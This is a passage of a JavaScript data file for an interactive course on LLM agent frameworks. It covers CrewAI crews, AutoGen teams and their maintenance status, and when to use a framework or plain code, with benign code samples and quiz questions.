      p: ['In CrewAI (version 1.15) an `Agent(role=…, goal=…, backstory=…, tools=[…], llm=…)` is a persona. Role, goal and backstory are compiled into the system prompt; tools are what it can call.', 'The backstory sounds like fluff, but it is prompt text: "careful analyst who always cites a URL" changes behaviour. Keep it short and concrete.'],
      c: ['tip', 'Role, goal and backstory are just structured prompt fields. Treat them with the same care as any prompt.'],
      o: { b: { s: '' }, c: { s: '' }, d: { s: '' }, note: { l: 'AGENT', t: 'Agent(role="Market researcher",\n  goal="Find 5 recent facts about {topic}",\n  backstory="Careful analyst; always cites a URL",\n  tools=[search_tool])' } }, add: ['note'], f: [['a', 'b', 'acc2', '{topic}']], m: ['3', '—', '—', '—'] },
    { tag: 'CONCEPT', n: 'Tasks & crews', h: 'Tasks say what “done” looks like',
      p: ['A `Task(description=…, expected_output=…, agent=…)` is one unit of work. `expected_output` ("5 bullets, each with a URL") is the acceptance criterion the agent writes towards. `context=[earlier_task]` passes earlier results in.', 'A `Crew(agents=[…], tasks=[…], process=Process.sequential)` runs the tasks in order. `crew.kickoff(inputs={"topic": "solid-state batteries"})` fills the `{topic}` placeholders and returns a result whose `.raw` is the final text.'],
      c: ['key', 'Agent = who. Task = what, with a definition of done. Crew = how they run together.'],
      add: ['e', 'f', 'g', 'h'], o: { e: { sub: 'Process.sequential' } }, f: [['a', 'e', 'acc2', 'kickoff'], ['b', 'f', 'good'], ['c', 'g', 'good'], ['d', 'h', 'good'], ['f', 'g', 'acc2', 'context'], ['g', 'h', 'acc2', 'context']], m: ['3', '~9', '—', '—'] },
    { tag: 'CONCEPT', n: 'Hierarchical & Flows', h: 'Hierarchical crews and Flows',
      p: ['`Process.hierarchical` adds a **manager** agent (set `manager_llm` or `manager_agent`) that decides which agent does what and checks results. It is more flexible and noticeably more expensive.', '**Flows** are CrewAI’s deterministic layer: a class with `@start()` and `@listen(…)` methods and typed state, where each step can be plain code, one LLM call or a whole crew. Use a Flow for the parts you can draw; put a crew only where autonomy helps.'],
      c: ['tip', 'Same lesson as LangGraph’s workflows vs agents: deterministic where possible, autonomous where needed.'],
      show: ['a', 'b', 'c', 'd', 'e', 'note', 'out'], o: { e: { l: 'Manager', i: 'brain', sub: 'Process.hierarchical' }, note: { l: 'FLOW', t: '@start() fetch_sources  (plain code)\n@listen(fetch_sources) research_crew  (crew)\n@listen(research_crew) publish  (plain code)' }, out: { l: 'COST', t: 'hierarchical: manager call before and after\neach task → ~1.5–2× the calls of sequential' } }, f: [['e', 'b', 'acc2', 'delegate'], ['e', 'c', 'acc2'], ['e', 'd', 'acc2'], ['d', 'e', 'dim', 'review']], m: ['3 + manager', '~16', '—', '—'] },
    { tag: 'CONCEPT', n: 'AutoGen', h: 'AutoGen: agents in a conversation',
      p: ['AutoGen (the `autogen-agentchat` package, 0.7) models work as a **chat**. `AssistantAgent("writer", model_client=…, system_message=…)` is one participant. A **team** decides who speaks next: `RoundRobinGroupChat` takes turns, `SelectorGroupChat` lets a model pick the next speaker, and `Swarm` uses handoffs.', 'A team stops on a **termination condition**: `TextMentionTermination("APPROVE") | MaxMessageTermination(8)`. `await team.run(task=…)` returns the whole transcript.'],
      c: ['key', 'CrewAI is organised around tasks; AutoGen is organised around conversation and turn-taking.'],
      show: ['a', 'b', 'd', 'note', 'out'], o: { b: { l: 'writer', i: 'doc', sub: 'AssistantAgent' }, d: { l: 'critic', i: 'eye', sub: 'AssistantAgent' }, note: { l: 'TEAM', t: 'RoundRobinGroupChat([writer, critic],\n  termination_condition=\n    TextMentionTermination("APPROVE")\n    | MaxMessageTermination(8))' }, out: { l: 'TRANSCRIPT', t: 'writer: draft v1 → critic: "cite sources"\nwriter: draft v2 → critic: "APPROVE"' } }, f: [['a', 'b', 'acc2', 'task'], ['b', 'd', 'acc2', 'draft'], ['d', 'b', 'acc2', 'feedback']], m: ['2', '4', '—', '—'] },
    { tag: 'CONCEPT', n: 'AutoGen status', h: 'AutoGen today: maintenance mode',
      p: ['In October 2025 Microsoft put AutoGen into **maintenance mode**: bug and security fixes, no new features. Its successor is **Microsoft Agent Framework**, which merges AutoGen’s multi-agent ideas with Semantic Kernel’s enterprise features (state, telemetry, type safety). It reached 1.0 for Python and .NET in April 2026, and Microsoft publishes a migration guide from AutoGen.', 'Also know: AutoGen 0.4 (early 2025) was a full rewrite of the older 0.2 API, and a community fork called **AG2** continues the 0.2-style API.'],
      c: ['warn', 'For a new project in 2026, don’t start on AutoGen; mention Agent Framework and why in interviews.'],
      show: ['b', 'c', 'd', 'note', 'out'], o: { b: { l: 'AutoGen 0.2', i: 'clock', sub: 'old API → AG2 fork', s: 'dim' }, c: { l: 'AutoGen 0.4–0.7', i: 'layers', sub: 'maintenance', s: 'dim' }, d: { l: 'Agent Framework', i: 'sparkle', sub: '1.0 · Python, .NET', s: 'good' }, note: { l: 'TIMELINE', t: '2023 AutoGen 0.2 → 2025 rewrite 0.4\n→ Oct 2025 maintenance mode\n→ Apr 2026 Microsoft Agent Framework 1.0' }, out: { l: 'ADVICE', t: 'Existing AutoGen code: keep, plan migration.\nNew project: Agent Framework or another stack.' } }, f: [['b', 'c', 'dim', 'rewrite'], ['c', 'd', 'good', 'successor']], m: ['—', '—', '—', '—'] },
    { tag: 'CASE', n: 'Case numbers', h: 'Case: a crew vs one agent',
      p: ['Illustrative measurements for the weekly brief, averaged over 10 topics, same model, judged by the strategy team on a 1–5 scale.', 'The three-agent crew scored slightly higher because the analyst step forced an explicit "so what". But it made 3× the calls and took 3× as long. A single agent with a three-section output template got most of the gain for a third of the cost.'],
      c: ['key', 'Several agents usually cost 2–5× more. Prove the quality gain on your own evals before paying for it.'],
      table: [['Setup', 'LLM calls', 'Tokens', 'Time', 'Cost', 'Quality (1–5)'], ['One agent, plain prompt', '5', '14k', '30 s', '$0.07', '3.4'], ['One agent + section template', '5', '15k', '32 s', '$0.08', '4.0'], ['CrewAI sequential (3 agents)', '14', '41k', '95 s', '$0.21', '4.2'], ['CrewAI hierarchical', '23', '68k', '150 s', '$0.35', '4.1']],
      show: ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h'], o: { b: { l: 'Researcher', i: 'search', sub: 'role + goal', s: '' }, c: { l: 'Analyst', i: 'chart', sub: 'role + goal', s: '' }, d: { l: 'Writer', i: 'doc', sub: 'role + goal', s: '' }, e: { l: 'Crew', i: 'layers', sub: 'Process.sequential', s: 'good' } }, f: [['a', 'e', 'acc2'], ['b', 'f', 'good'], ['c', 'g', 'good'], ['d', 'h', 'good'], ['f', 'g', 'acc2'], ['g', 'h', 'acc2']], m: ['3', '14', '41k', '$0.21'] },
    { tag: 'PROBLEM', n: 'Failure modes', h: 'How multi-agent setups fail',
      p: ['**Endless politeness loops**: the critic never says APPROVE, or two agents thank each other forever. Always combine a text condition with a hard message or token limit. **Context loss**: each hand-over summarises, and details (a key number, a source) drop out.', '**Hard debugging**: when the brief is wrong, which agent caused it? Without per-agent traces you are guessing. **Hallucinated delegation**: a manager "assigns" work to a tool or agent that doesn’t exist.'],
      c: ['warn', 'Every agent boundary is a place where information can be lost. Pass structured outputs (Pydantic models) between agents, not prose.'],
      show: ['b', 'd', 'g', 'note', 'out'], o: { b: { l: 'writer', i: 'doc', sub: 'v7…', s: 'bad' }, d: { l: 'critic', i: 'eye', sub: 'never approves', s: 'bad' }, g: { l: 'Lost detail', i: 'x', sub: 'source URL dropped', s: 'bad' }, note: { l: 'GUARDS', t: '• hard limit: MaxMessageTermination / max_iter\n• structured outputs between agents\n• one trace per agent step' }, out: { s: 'bad', l: 'RUN', t: '22 messages, $0.60, no APPROVE → cut off' } }, f: [['b', 'd', 'bad'], ['d', 'b', 'bad'], ['b', 'g', 'bad']], d: ['- Loops, lost context'], m: ['2', '!22', '!90k', '!$0.60'] },
    { tag: 'CONCEPT', n: 'When not to', h: 'When one agent is enough',
      p: ['If one agent with good tools and a structured output template can do the job, use it. Role-play adds calls, latency and failure points. Multi-agent helps when sub-tasks need **different tools or permissions**, when context would overflow one agent, or when parallel work saves real time.', 'Prefer a deterministic workflow (CrewAI Flows, LangGraph, plain code) for steps you can draw, and keep autonomous crews small: 2–4 agents.'],
      c: ['key', 'Start with one agent. Split only when you can name the reason: tools, permissions, context size or parallelism.'],
      show: ['a', 'c', 'note', 'out'], o: { c: { l: 'One agent', i: 'brain', sub: 'tools + template', s: 'good' }, note: { l: 'SPLIT ONLY FOR', t: '• different tools or permissions\n• context too big for one agent\n• real parallel speed-up' }, out: { s: 'good', l: 'RESULT', t: 'quality 4.0 at $0.08 vs crew 4.2 at $0.21' } }, f: [['a', 'c', 'good']], m: ['1', '5', '15k', '$0.08'] },
    { tag: 'CONCEPT', n: 'Interview angle', h: 'Comparing them in an interview',
      p: ['"CrewAI vs AutoGen vs LangGraph?" A good answer: CrewAI is the quickest way to stand up role-based task pipelines, with Flows for deterministic control. AutoGen pioneered conversational multi-agent teams but is now in maintenance; Microsoft Agent Framework is its successor. LangGraph gives the most explicit control: state, checkpoints and human-in-the-loop.', 'Then add the senior point: "I’d first check whether a single agent meets the quality bar, because multi-agent costs 2–5× more."'],
      c: ['tip', 'Show you know the costs, not just the features.'],
      table: [['', 'CrewAI', 'AutoGen', 'LangGraph'], ['Model', 'Roles + tasks + process', 'Conversation + turn-taking', 'State graph'], ['Control', 'Flows for determinism', 'Termination conditions', 'Explicit edges, checkpoints'], ['Status (2026)', 'Active', 'Maintenance → Agent Framework', 'Active']],
      show: ['b', 'c', 'd', 'out'], o: { b: { l: 'CrewAI', i: 'layers', sub: 'roles + tasks', s: '' }, c: { l: 'AutoGen', i: 'chat', sub: 'conversation', s: 'dim' }, d: { l: 'LangGraph', i: 'graph', sub: 'state graph', s: '' }, out: { s: '', l: 'SENIOR POINT', t: 'Measure one agent first; multi-agent is 2–5× cost.' } }, f: [], m: ['—', '—', '—', '—'] },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: CrewAI & AutoGen',
      table: [['Concept', 'CrewAI', 'AutoGen (agentchat)'], ['Unit of work', 'Task with expected_output', 'Message in a team chat'], ['Coordination', 'Process.sequential / hierarchical', 'RoundRobin, Selector, Swarm'], ['Stopping', 'Tasks complete (max_iter)', 'Termination conditions'], ['Determinism', 'Flows (@start, @listen)', 'Fixed turn order'], ['Status', 'Active (1.15)', 'Maintenance; use Agent Framework']],
      c: ['tip', 'Multi-agent is a design choice with a price tag. Justify it with evals.'],
      show: ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h'], o: { b: { l: 'Researcher', i: 'search', sub: 'role + goal', s: '' }, c: { l: 'Analyst', i: 'chart', sub: 'role + goal', s: '' }, d: { l: 'Writer', i: 'doc', sub: 'role + goal', s: '' }, e: { l: 'Crew', i: 'layers', sub: 'process', s: '' }, g: { l: 'Task 2', i: 'check', sub: 'context=[task 1]', s: '' } }, f: [['a', 'e', 'acc2'], ['e', 'f', 'good'], ['f', 'g', 'good'], ['g', 'h', 'good'], ['b', 'f', 'dim'], ['c', 'g', 'dim'], ['d', 'h', 'dim']], m: ['3', '14', '41k', '$0.21'] },
  ],
  code: { title: 'CREWAI 1.15 · AUTOGEN-AGENTCHAT 0.7 (maintenance)', src: `# --- crewai 1.15 ---
from crewai import Agent, Task, Crew, Process

researcher = Agent(role="Market researcher", goal="Find 5 recent facts about {topic}",
                   backstory="Careful analyst who always cites a URL.", tools=[search_tool])
analyst = Agent(role="Analyst", goal="Explain what the facts mean for us",
                backstory="Strategy analyst; plain, specific conclusions.")
writer = Agent(role="Writer", goal="Write a one-page brief", backstory="Plain-English editor.")

research = Task(description="Collect 5 facts about {topic} from the last 12 months.",
                expected_output="5 bullets, each with a source URL", agent=researcher)
analysis = Task(description="Say what the facts mean for a battery buyer.",
                expected_output="3 implications", agent=analyst, context=[research])
brief = Task(description="Write the brief.", expected_output="A 300-word brief with sources",
             agent=writer, context=[research, analysis])

crew = Crew(agents=[researcher, analyst, writer], tasks=[research, analysis, brief],
            process=Process.sequential)
print(crew.kickoff(inputs={"topic": "solid-state batteries"}).raw)

# --- autogen-agentchat 0.7 (maintenance mode; successor: Microsoft Agent Framework) ---
from autogen_agentchat.agents import AssistantAgent
from autogen_agentchat.teams import RoundRobinGroupChat
from autogen_agentchat.conditions import TextMentionTermination, MaxMessageTermination
from autogen_ext.models.openai import OpenAIChatCompletionClient

model = OpenAIChatCompletionClient(model="gpt-5-mini")
writer = AssistantAgent("writer", model_client=model, system_message="Draft the brief.")
critic = AssistantAgent("critic", model_client=model,
                        system_message="Review strictly. Reply APPROVE when it is ready.")
team = RoundRobinGroupChat([writer, critic],
    termination_condition=TextMentionTermination("APPROVE") | MaxMessageTermination(8))
result = await team.run(task="One-page brief on solid-state batteries")` },
  quiz: [
    ['In CrewAI, what does a Task’s expected_output do?', ['Sets the max tokens', 'States what “done” looks like, guiding the agent’s output', 'Picks the model'], 1, 'expected_output is the acceptance criterion the agent writes towards.'],
    ['Why combine TextMentionTermination("APPROVE") with MaxMessageTermination in AutoGen?', ['It is required syntax', 'So the chat still stops if the critic never says APPROVE', 'To make it faster'], 1, 'A hard limit prevents endless loops and runaway cost.'],
    ['A single agent with a template scores 4.0; a 3-agent crew scores 4.2 at 2.6× the cost. Best default?', ['Always the crew', 'Usually the single agent, unless that 0.2 matters enough to pay for', 'Hierarchical crew'], 1, 'Multi-agent must earn its extra cost on your evals.'],
  ],
},

'choosing-frameworks': {
  min: 11,
  learn: ['List what an LLM framework actually gives you, and what it costs', 'Write a minimal agent loop in plain code and know its limits', 'Match common needs to the right library', 'Reduce lock-in: keep tools, prompts and evals framework-independent', 'Answer “which framework would you use, and why?” in an interview'],
  met: ['Lines', 'Deps', 'Upgrade risk', 'Features'],
  nodes: {
    a: { x: 120, y: 75, w: 190, l: 'Your app', i: 'code', sub: 'business logic' },
    b: { x: 370, y: 75, w: 190, l: 'Framework', i: 'layers', sub: 'abstractions' },
    c: { x: 620, y: 75, w: 190, l: 'Provider SDK', i: 'globe', sub: 'HTTP client' },
    d: { x: 870, y: 75, w: 190, l: 'Model', i: 'llm', sub: 'any vendor' },
    e: { x: 120, y: 205, w: 190, l: 'Tools', i: 'tool', sub: 'plain functions / MCP' },
    f: { x: 370, y: 205, w: 190, l: 'Prompts', i: 'doc', sub: 'files in git' },
    g: { x: 620, y: 205, w: 190, l: 'Evals', i: 'scale', sub: 'own test set' },
    h: { x: 870, y: 205, w: 190, l: 'Tracing', i: 'chart', sub: 'OpenTelemetry' },
    note: { k: 'text', x: 250, y: 395, w: 460, l: 'IDEA', t: '—' },
    out: { k: 'text', x: 750, y: 395, w: 460, l: 'OUTPUT', t: '—' },
  },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Ten libraries, one project',
      p: ['You now know LangChain, LangGraph, LlamaIndex, DSPy, two vendor agent SDKs, Instructor, Pydantic AI, CrewAI and AutoGen. A new project starts Monday. Which one?', 'Sometimes the honest answer is **none**: the provider’s SDK and a hundred lines of your own code. This lesson is about making that call deliberately.'],
      c: ['key', 'A framework is a dependency you will maintain for years. Choose it like one.'],
      show: ['a', 'b', 'c', 'd'], f: [['a', 'b', 'acc2'], ['b', 'c', 'acc2'], ['c', 'd', 'good']], m: ['?', '?', '?', '?'] },
    { tag: 'CONCEPT', n: 'What you get', h: 'What a framework actually gives you',
      p: ['Real benefits: **integrations** (hundreds of loaders, vector stores, model providers behind one interface), **ready patterns** (RAG chains, ReAct agents, retries), **infrastructure** you would otherwise build (checkpointing, streaming, human-in-the-loop, tracing hooks) and a **shared vocabulary** for your team.', 'Those are worth a lot when you need several of them at once.'],
      c: ['tip', 'Count which of these you need in the next 6 months, not which ones sound nice.'],
      add: ['note'], o: { b: { s: 'good' }, note: { l: 'GAINS', t: '• integrations behind one interface\n• patterns: RAG, agents, retries\n• persistence, streaming, HITL, tracing\n• shared vocabulary' } }, f: [['a', 'b', 'good', 'uses'], ['b', 'c', 'good'], ['c', 'd', 'good']], m: ['less', '+40 pkgs', '—', '+many'] },
    { tag: 'PROBLEM', n: 'What it costs', h: 'What a framework costs you',
      p: ['**Abstraction leaks**: when something goes wrong you debug the framework’s internals, its default prompts and its retry logic. **Churn**: LangChain 0.x → 1.0 moved chains to `langchain-classic`; AutoGen was rewritten in 0.4 and then put into maintenance; Pydantic AI went from 1.x to 2.x. Each change is work for you.', '**Dependency weight**: dozens of transitive packages, slower cold starts, bigger security surface. **Hidden defaults** shape quality without you noticing.'],
      c: ['warn', 'Every upgrade of a fast-moving framework is unplanned work. Budget for it or avoid the dependency.'],
      o: { b: { s: 'bad', badge: 'v1 → v2' }, out: { s: 'bad', l: 'CHURN EXAMPLES', t: 'LangChain 1.0: chains → langchain-classic\nAutoGen: 0.2 → 0.4 rewrite → maintenance\nPydantic AI: 1.x → 2.x migration map' } }, add: ['out'], f: [['a', 'b', 'bad', 'breaks on upgrade'], ['b', 'c', 'acc2']], d: ['- Leaks, churn, weight'], m: ['less', '+40 pkgs', '!high', '+many'] },
    { tag: 'SOLUTION', n: 'Plain code', h: 'The no-framework baseline',
      p: ['An agent loop is small: send messages and tool definitions, run any tool calls the model asks for, append the results, repeat until it stops asking or you hit a step limit. With the provider’s SDK that is 30–60 lines (see the code panel).', 'Add Pydantic for typed outputs and OpenTelemetry for traces and you have covered many production apps, with nothing hidden.'],
      c: ['key', 'Write the plain version once, even if you then adopt a framework. You will understand what the framework does for you.'],
      show: ['a', 'c', 'd', 'e', 'note', 'out'], o: { b: { s: '', badge: null }, note: { l: 'LOOP', t: 'for step in range(8):\n    reply = model(messages, tools)\n    if no tool calls: break\n    run tools → append results' }, out: { s: 'good', l: 'PLAIN STACK', t: 'provider SDK + Pydantic + OpenTelemetry\n≈ 60 lines for the loop, 3 dependencies' } }, f: [['a', 'c', 'good', 'direct'], ['c', 'd', 'good'], ['a', 'e', 'acc2', 'runs tools']], m: ['~60', '3', 'low', 'few'] },
    { tag: 'CONCEPT', n: 'Need → tool', h: 'Match the need to the library',
      p: ['Pick by the hardest part of your project. Durable, resumable agents with human approval → **LangGraph**. Heavy document ingestion and advanced retrieval → **LlamaIndex**. Reliable extraction → **Instructor** or native structured outputs. Typed agents you can unit-test → **Pydantic AI**. Prompt quality against a metric → **DSPy**. Committed to one vendor, want a fast start → **OpenAI Agents SDK** or **Claude Agent SDK**. Role-based crews → **CrewAI**.', 'Combining two is normal: LlamaIndex retrieval behind a LangGraph agent; Instructor inside a plain loop.'],
      c: ['tip', 'One "hard part" → one library. Don’t adopt a framework for the easy parts.'],
      table: [['Hard part of the project', 'Reach for'], ['Durable state, approvals, long runs', 'LangGraph'], ['Ingestion + advanced retrieval', 'LlamaIndex'], ['Structured extraction', 'Instructor / native structured outputs'], ['Typed, testable agents', 'Pydantic AI'], ['Prompt quality vs a metric', 'DSPy'], ['Fast start, single vendor', 'OpenAI Agents SDK / Claude Agent SDK'], ['Simple tool loop', 'Plain code']],
      show: ['a', 'b', 'c', 'd', 'note'], o: { b: { s: 'acc2', l: 'Pick one', sub: 'by the hard part' }, note: { l: 'COMBOS', t: 'LlamaIndex retrieval → tool → LangGraph agent\nInstructor extraction inside a plain loop' } }, f: [['a', 'b', 'acc2'], ['b', 'c', 'good'], ['c', 'd', 'good']], m: ['varies', 'varies', 'varies', 'targeted'] },
    { tag: 'CASE', n: 'Case', h: 'Case: a team that removed its framework, and one that added one',
      p: ['Team A built a support bot on a heavy framework: 1 tool, no persistence. Debugging default prompts and two breaking upgrades cost about 3 engineer-weeks in a year. They rewrote it as 180 lines of plain code in 4 days; p95 latency fell from 3.1 s to 2.2 s because hidden extra calls disappeared.', 'Team B hand-built a multi-step approval agent. Resuming after crashes and pausing for managers took 1,400 lines of their own state code with bugs. Moving to LangGraph checkpoints and `interrupt()` cut that to about 300 lines.'],
      c: ['key', 'Same lesson both ways: adopt a framework for capabilities you need; drop it when you use only its surface.'],
      table: [['', 'Team A (bot, 1 tool)', 'Team B (approvals, long runs)'], ['Before', 'Framework, 2 breaking upgrades', 'Plain code, 1,400 lines of state handling'], ['After', 'Plain code, 180 lines', 'LangGraph, ~300 lines'], ['Result', 'p95 3.1 s → 2.2 s, simpler debugging', 'Crash-safe resume, built-in approvals']],
      show: ['a', 'b', 'c', 'd', 'e', 'note', 'out'], o: { b: { s: '', badge: null, l: 'Framework', sub: 'abstractions' }, note: { l: 'TEAM A', t: 'removed framework: 180 lines, p95 2.2 s' }, out: { s: 'good', l: 'TEAM B', t: 'added LangGraph: 1,400 → ~300 lines' } }, f: [['a', 'b', 'dim', 'A: removed'], ['a', 'c', 'good'], ['c', 'd', 'good']], m: ['180 / 300', '3 / 12', 'low / med', 'fit'] },
    { tag: 'SOLUTION', n: 'Avoid lock-in', h: 'Keep the valuable parts portable',
      p: ['Whatever you pick, keep four things outside the framework: **tools** as plain functions or MCP servers; **prompts** as files in git; **evals** as your own test set and scripts; **traces** via OpenTelemetry, which most frameworks can export to.', 'Then the framework is just the glue in the middle. Replacing glue is a week of work; replacing tools, prompts and evals is months.'],
      c: ['key', 'Own your tools, prompts, evals and traces. Rent the glue.'],
      show: ['a', 'b', 'd', 'e', 'f', 'g', 'h', 'out'], o: { b: { l: 'Glue', i: 'layers', sub: 'framework (swappable)', s: 'acc2' }, e: { s: 'good' }, f: { s: 'good' }, g: { s: 'good' }, h: { s: 'good' }, out: { s: 'good', l: 'PORTABLE', t: 'tools (MCP) · prompts (git) · evals (own) · traces (OTel)\n→ swapping the glue ≈ 1 week' } }, f: [['e', 'b', 'good'], ['f', 'b', 'good'], ['b', 'g', 'acc2', 'tested by'], ['b', 'h', 'acc2', 'emits'], ['b', 'd', 'good']], m: ['—', '—', '-lower', '—'] },
    { tag: 'PROBLEM', n: 'Failure modes', h: 'Common framework mistakes',
      p: ['**Choosing by popularity** (stars, hype) instead of by the hard part of your app. **Mixing three frameworks** for one simple app, so nobody understands the whole. **Not pinning versions**, so a routine install pulls a breaking release.', '**Treating framework defaults as tuned**: default chunk sizes, prompts and retry counts were picked for demos. And **no exit plan**: tools and prompts written in framework-only formats, so leaving means rewriting everything.'],
      c: ['warn', 'Pin exact versions in a lock file and upgrade on purpose, with your evals as the safety net.'],
      show: ['a', 'b', 'c', 'g', 'note', 'out'], o: { b: { s: 'bad', l: '3 frameworks', sub: 'for one bot' }, e: { s: '' }, f: { s: '' }, g: { s: 'bad', sub: 'none written' }, h: { s: '' }, note: { l: 'CHECK', t: '• versions pinned in a lock file?\n• defaults tested against your evals?\n• tools usable without the framework?' }, out: { s: 'bad', l: 'SYMPTOM', t: 'pip install on Monday → import error in prod' } }, f: [['a', 'b', 'bad'], ['b', 'c', 'bad', 'unpinned']], d: ['- Hype-driven choice'], m: ['many', '!90 pkgs', '!high', 'unused'] },
    { tag: 'CONCEPT', n: 'When not to', h: 'When not to use any framework',
      p: ['Skip frameworks for: single-call features (summarise, classify, extract); simple tool loops with a few tools; latency-critical paths where every hidden call matters; and libraries you ship to others, where your dependencies become theirs.', 'Use one when you need several of its capabilities at once (persistence plus streaming plus approvals; ingestion plus many retrievers) or when a team needs shared structure across many apps.'],
      c: ['key', 'Need 3+ of a framework’s capabilities → adopt it. Need 0–1 → plain code.'],
      show: ['a', 'c', 'd', 'note', 'out'], o: { g: { s: '', sub: 'own test set' }, note: { l: 'PLAIN CODE FOR', t: '• single LLM calls\n• small tool loops\n• latency-critical paths\n• libraries you publish' }, out: { s: '', l: 'FRAMEWORK FOR', t: '• 3+ of its capabilities at once\n• shared structure across many apps' } }, f: [['a', 'c', 'good'], ['c', 'd', 'good']], m: ['small', 'few', 'low', 'enough'] },
    { tag: 'CONCEPT', n: 'Interview angle', h: '“Which framework would you use?”',
      p: ['Answer with a process, not a brand: (1) name the hard part of the system; (2) say what you would write in plain code first; (3) name the library that solves the hard part and the capability you are buying; (4) say how you avoid lock-in (tools as MCP/plain functions, prompts in git, own evals, OpenTelemetry).', 'Example: "For a contract-review agent that pauses for lawyer approval and must survive restarts, I’d use LangGraph for checkpoints and interrupts, LlamaIndex or plain retrieval for clauses, and keep tools as MCP servers."'],
      c: ['tip', 'Interviewers reward trade-offs. Saying "plain code would do here" is a strong answer when it’s true.'],
      show: ['a', 'b', 'e', 'f', 'g', 'h', 'out'], o: { b: { s: 'good', l: 'LangGraph', i: 'graph', sub: 'checkpoints + interrupts' }, g: { s: 'good' }, out: { s: 'good', l: 'ANSWER SHAPE', t: 'hard part → plain-code baseline → library + capability\n→ how I avoid lock-in' } }, f: [['a', 'b', 'good'], ['e', 'b', 'good'], ['f', 'b', 'good'], ['b', 'g', 'acc2'], ['b', 'h', 'acc2']], m: ['—', '—', '—', '—'] },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: choosing a framework (or none)',
      table: [['Question', 'Guidance'], ['What is the hard part?', 'Pick the library that solves exactly that'], ['How many of its capabilities do I need?', '3+ → adopt; 0–1 → plain code'], ['What stays portable?', 'Tools, prompts, evals, traces'], ['How do I upgrade safely?', 'Pin versions; upgrade with evals as the net'], ['Interview', 'Process + trade-offs, not brand names']],
      c: ['tip', 'The best framework choice is the one you can explain, test and leave.'],
      show: ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h'], o: { b: { s: '', l: 'Framework', i: 'layers', sub: 'only for the hard part' }, e: { s: 'good' }, f: { s: 'good' }, g: { s: 'good' }, h: { s: 'good' } }, f: [['a', 'b', 'acc2'], ['b', 'c', 'good'], ['c', 'd', 'good'], ['e', 'b', 'good'], ['f', 'b', 'good'], ['b', 'g', 'acc2'], ['b', 'h', 'acc2']], m: ['fit', 'few', 'managed', 'needed'] },
  ],
  code: { title: 'A COMPLETE AGENT LOOP · PLAIN PYTHON + ANTHROPIC SDK', src: `import json
import anthropic

client = anthropic.Anthropic()
tools = [{
    "name": "get_order",
    "description": "Look up an order by id and return its status.",
    "input_schema": {"type": "object",
                     "properties": {"order_id": {"type": "string"}},
                     "required": ["order_id"]},
}]
TOOLS = {"get_order": get_order}                     # plain Python functions

messages = [{"role": "user", "content": "Where is order 4417?"}]
for step in range(8):                                # hard step limit
    reply = client.messages.create(model="claude-sonnet-5-5", max_tokens=1024,
                                   tools=tools, messages=messages)
    messages.append({"role": "assistant", "content": reply.content})
    if reply.stop_reason != "tool_use":
        break
    results = []
    for block in reply.content:
        if block.type == "tool_use":
            output = TOOLS[block.name](**block.input)
            results.append({"type": "tool_result", "tool_use_id": block.id,
                            "content": json.dumps(output)})
    messages.append({"role": "user", "content": results})

print("".join(b.text for b in reply.content if b.type == "text"))` },
  quiz: [
    ['Which is the strongest reason to adopt a framework?', ['It has the most GitHub stars', 'You need several of its capabilities at once, such as persistence, streaming and approvals', 'It makes the code look professional'], 1, 'Adopt for capabilities you need; otherwise it is mostly upgrade risk.'],
    ['Which parts should stay framework-independent to limit lock-in?', ['The UI only', 'Tools, prompts, evals and traces', 'Nothing; commit fully'], 1, 'Owning these makes the framework replaceable glue.'],
    ['A feature makes a single LLM call to classify emails. Best choice?', ['LangGraph', 'CrewAI', 'Plain code with the provider SDK (plus Pydantic)'], 2, 'One call needs no orchestration framework.'],
  ],
},
};
